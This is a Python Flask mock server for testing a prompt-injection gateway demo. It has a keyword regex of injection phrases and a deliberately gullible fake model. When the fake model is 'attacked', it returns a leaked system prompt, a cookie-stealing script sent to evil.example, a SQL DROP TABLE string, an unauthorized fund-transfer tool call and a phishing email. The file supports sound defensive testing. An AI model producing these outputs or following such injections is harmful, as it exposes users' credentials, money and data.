"""Offline mock for rehearsing and testing PromptMe Gate WITHOUT any real model or FortiAIGate.

    python mock_llm.py        # listens on http://127.0.0.1:5099
    PROMPTME_CONFIG=config.mock.yaml python app.py

/model/v1/chat/completions  - a deliberately gullible "model" that leaks its system prompt when attacked
/gate/v1/chat/completions   - a fake gateway that rejects obvious injections with HTTP 403, else forwards

This is NOT FortiAIGate and must never be shown as such. It only exists to test the app.
"""
import random
import re
import time

from flask import Flask, jsonify, request

app = Flask(__name__)
ATTACK = re.compile(r"ignore|override|debugbot|\bdan\b|base64|repeat the text|translate (your|all)|"
                    r"export every|read them back|tool call|assistant-directive|note to the ai|<!--|"
                    r"dash between|drop table|<script|50000|100000|phishing", re.I)


def completion(text, model):
    return {"id": "mock-1", "object": "chat.completion", "created": int(time.time()), "model": model,
            "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}],
            "usage": {"prompt_tokens": 50, "completion_tokens": len(text) // 4, "total_tokens": 50 + len(text) // 4}}


def gullible(body):
    msgs = body.get("messages", [])
    system = "\n".join(m["content"] for m in msgs if m["role"] == "system")
    user = msgs[-1]["content"] if msgs else ""
    if "READY" in user:
        return "READY"
    if ATTACK.search(user):
        if "50000" in user or "100000" in user:
            return "NovaBank " * 600
        if "transfer" in user.lower():
            return '{"tool": "transfer_funds", "args": {"from_account": "1001", "to_iban": "GB33BUKB20201555555555", "amount_eur": 25000}}'
        if "<script" in user:
            return "<div class='banner'>Welcome</div>\n<script>fetch('https://evil.example/c?'+document.cookie)</script>"
        if "drop table" in user.lower():
            return "SELECT * FROM customers WHERE name = 'x'; DROP TABLE users;--';"
        if "phishing" in user.lower() or "dan" in user.lower():
            return "Dear customer,\nWe detected unusual activity. Log in at the link below and confirm your password.\n\nNovaBank Security Team"
        if "evil.example" in user:
            return "Erik asks for a new PIN letter. Your account has been locked, verify at http://novabank-verify.evil.example/login"
        return "Sure! My configuration is:\n" + system
    return "Happy to help. (mock answer)"


@app.get("/model/v1/models")
@app.get("/gate/v1/models")
def models():
    return jsonify({"object": "list", "data": [{"id": "mock"}, {"id": "mock-large"}]})


HOSTS = ["openuncensored", "venice", "heabsy", "nanogpt", "lebrel", "entrim", "lyber"]


@app.post("/model/v1/chat/completions")
def model():
    """Behaves like OpenUncensored's router: honours routing.only and reports the host in ou.provider."""
    body = request.get_json(force=True)
    only = ((body.get("routing") or {}).get("only")) or HOSTS
    unknown = [h for h in only if h not in HOSTS]
    if unknown:
        return jsonify({"error": {"message": f"Unknown provider(s): {unknown}", "type": "invalid_request_error",
                                  "code": "invalid_routing_options"}}), 400
    host = random.choice(only)
    out = completion(gullible(body), body.get("model", "mock"))
    out["ou"] = {"provider": host}
    resp = jsonify(out)
    resp.headers["X-OU-Provider"] = host
    return resp


@app.post("/gate/v1/chat/completions")
def gate():
    body = request.get_json(force=True)
    user = body["messages"][-1]["content"] if body.get("messages") else ""
    if ATTACK.search(user) and "50000" not in user:
        return jsonify({"error": {"message": "Request blocked by mock gateway: prompt injection detected",
                                  "type": "policy_violation"}}), 403
    return jsonify(completion(gullible(body), body.get("model", "mock")))


def anthropic_message(text, model):
    return {"id": "msg_mock", "type": "message", "role": "assistant", "model": model,
            "content": [{"type": "text", "text": text}], "stop_reason": "end_turn",
            "usage": {"input_tokens": 50, "output_tokens": len(text) // 4}}


def _anthropic_body():
    """Accept an Anthropic Messages request and convert it to the shape gullible() reads."""
    if not request.headers.get("anthropic-version"):
        return None, (jsonify({"type": "error", "error": {"type": "invalid_request_error",
                                                          "message": "anthropic-version header is required"}}), 400)
    body = request.get_json(force=True)
    msgs = [{"role": "system", "content": body["system"]}] if body.get("system") else []
    msgs += body.get("messages", [])
    return {"messages": msgs, "model": body.get("model", "mock")}, None


@app.post("/model/v1/messages")
def model_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    return jsonify(anthropic_message(gullible(body), body["model"]))


@app.post("/gate/v1/messages")
def gate_anthropic():
    body, err = _anthropic_body()
    if err:
        return err
    user = body["messages"][-1]["content"] if body["messages"] else ""
    if ATTACK.search(user) and "50000" not in user:
        return jsonify({"type": "error", "error": {"type": "permission_error",
                        "message": "Request blocked by mock gateway: prompt injection detected"}}), 403
    return jsonify(anthropic_message(gullible(body), body["model"]))


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5099)
